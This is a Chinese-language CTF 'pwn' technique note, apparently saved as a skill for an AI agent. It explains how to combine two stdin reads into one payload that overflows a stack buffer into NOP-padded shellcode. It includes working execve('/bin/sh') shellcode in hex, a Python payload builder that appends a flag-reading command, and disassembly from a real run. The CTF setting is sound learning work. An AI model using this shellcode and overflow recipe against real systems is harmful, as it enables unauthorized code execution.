---
id: two-stage-read-single-send-concat
name: 两处 read(0,...) 的 payload 拼接：按第一段长度 ljust 补齐后一次投递
description: 同一函数两处 read(0,...) 时，按第一处 read 长度 ljust 补齐后与溢出段拼接，一次投递；填充用 0x90，shell 报错噪声行不代表失败。
tags: [pwn, harvested]
stage: search
domain: [pwn]
phase: expert
source: harvested
imported_at: 2026-12-04
---

# 两处 read(0,...) 的 payload 拼接：按第一段长度 ljust 补齐后一次投递

## 触发信号
- 反汇编里同一函数出现**两处** `read(0, ...)`：第一处写进一块缓冲区（如 mmap 返回的指针），第二处写进栈上局部缓冲区且长度远大于缓冲区（溢出点）。
- 团队按「一次投递一个 payload」的直觉，只发溢出段，结果 shellcode 区是空的 / 程序崩在跳转后。
- 或者反过来：把两段分两次 `send_input` 发，第一次返回后连接状态不明，第二次的字节被当成新连接的输入。

## 步骤
1. **确认两次 read 都从 fd 0 读**：`mov edi, 0` 出现在两处 `call read@plt` 之前。是同一个 stdin → 字节流按顺序被两次 read 依次消费，**可以一次发送拼接**。
2. **按 read 的长度精确切分**，不要靠猜：
   ```
   第 1 次 read(0, X, 0x100)  → 消费前 256 字节
   第 2 次 read(0, rbp-0x30, 0x100) → 消费接下来的字节
   ```
   所以 `payload = stage1.ljust(256, pad) + stage2`。`ljust` 是硬要求：`read` 会**吃满** 256 字节（只要流里有），stage1 短了就会把 stage2 的开头吞掉。
3. **stage1 用 NOP 填充而不是 `A`**：填充字节会落在可执行区，若跳转点落在填充里，`0x90` 能滑到 shellcode；`0x41`（`A`）是 `inc ecx`（REX 前缀错乱）会立刻崩。
4. **stage2 = padding + 覆盖地址**，padding 由栈布局算（`sub rsp,N` 与 `lea rax,[rbp-M]` 之差 + 8 saved rbp）。
5. **一次投递，末尾接命令**（交互式 shell 省往返）：
   ```python
   import struct
   sc = bytes.fromhex('4831f64831d25648bf2f62696e2f2f736857545f6a3b580f05')
   payload = sc.ljust(256, b'\x90') + b'A'*56 + struct.pack('<Q', 0x233000)
   payload += b'\ncat /flag; ls -la; echo DONE\n'
   print(len(payload), len(payload.hex()))   # 先量体积，hex 长度 = 字节数×2
   ```
6. **读回显时区分「噪声」与「真输出」**：shell 会把 stage1 里没被消费的残留 NOP 字节当成命令名，回显形如 `: 1: H1... not found`。这是**正常现象**，真正的命令输出在它后面。判据是「有没有出现 shell 报错行 / 命令输出」，而不是「第一行是否干净」。
7. **体积预算**：`send_input` 的参数上限约 20000 字符，hex 是字节数×2。320 字节 → 640 字符，安全；若 payload 接近 10000 字节，改用「先 read 到 .bss 再执行」的两段式，别把巨型字面量塞进参数。

## 证据
- 反汇编（本次实测）：`88a: mov rax,[rbp-8]` / `88e: mov edx,256` / `893: mov rsi,rax` / `896: mov edi,0` / `89b: call read@plt`（第 1 段，目标 = mmap 返回值）；`8ac: lea rax,[rbp-48]` / `8b0: mov edx,256` / `8b5: mov rsi,rax` / `8b8: mov edi,0` / `8bd: call read@plt`（第 2 段，溢出点）。
- 拼接自检：`len(payload)==320`，`payload[256:264] == 41*8`（stage2 的 padding 起点正确），`payload[-8:] == 0030230000000000`（小端 0x233000）。
- 远程回显：三条提示后出现 shell 报错噪声行 + `cat flag` 的真实输出 + `ls -la` 的目录列表，证明两段都被正确消费且 shell 已起。

## 坑
- **别分两次发送**：第一次 `send_input` 返回后，第二次可能落到新连接上（服务端每次连接 fork 新进程），导致 stage1 丢失。一次拼接最稳。
- **stage1 必须补齐到 read 长度**：`read` 吃满 256 字节，短了会吞掉 stage2 开头，表现为「返回地址错位、崩在进入 shellcode 前」。
- **填充用 `0x90` 不用 `A`**：可执行区里的 `0x41` 不是 NOP，跳进去必崩。
- **别把 shell 报错行当失败**：`/bin/sh: 1: <乱码> not found` 恰恰证明 shell 起来了；此时不要改偏移重发。
- **先量 hex 长度再投递**：`len(payload.hex())` 超过工具上限时，报错是「tool arguments were too large / the call was not executed」，载荷一个字节都没发出去 —— 别误判成偏移错。
